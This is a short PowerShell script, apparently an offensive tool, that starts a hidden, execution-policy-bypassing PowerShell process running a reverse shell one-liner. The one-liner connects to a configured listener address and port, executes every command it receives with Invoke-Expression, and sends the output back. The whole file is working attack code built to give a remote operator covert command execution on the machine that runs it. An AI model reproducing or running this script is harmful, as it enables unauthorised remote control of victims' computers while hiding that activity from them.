#requires -Version 5.1
<#
    Opens a hidden PowerShell and runs a one-liner reverse shell in the background.
#>

$ErrorActionPreference = 'Stop'

# ---------------- CONFIG ----------------
$LHOST = '10.10.14.5'
$LPORT = 4444
# ----------------------------------------

$PS = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"

# ---- the one-liner ----
$oneLiner = "`$c=New-Object Net.Sockets.TCPClient('$LHOST',$LPORT);" +
            "`$s=`$c.GetStream();[byte[]]`$b=0..65535|%{0};" +
            "while((`$i=`$s.Read(`$b,0,`$b.Length)) -ne 0){" +
            "`$d=(New-Object Text.ASCIIEncoding).GetString(`$b,0,`$i);" +
            "`$r=(iex `$d 2>&1|Out-String);" +
            "`$sb=([Text.Encoding]::ASCII).GetBytes(`$r);" +
            "`$s.Write(`$sb,0,`$sb.Length);`$s.Flush()};`$c.Close()"

# ---- open hidden PowerShell, run it, return immediately ----
Start-Process -FilePath $PS `
    -ArgumentList @(
        '-NoProfile','-NonInteractive','-WindowStyle','Hidden',
        '-ExecutionPolicy','Bypass','-Command',$oneLiner
    ) `
    -WindowStyle Hidden -LoadUserProfile:$false

Write-Host "Shell launched in background -> $LHOST`:$LPORT"
exit
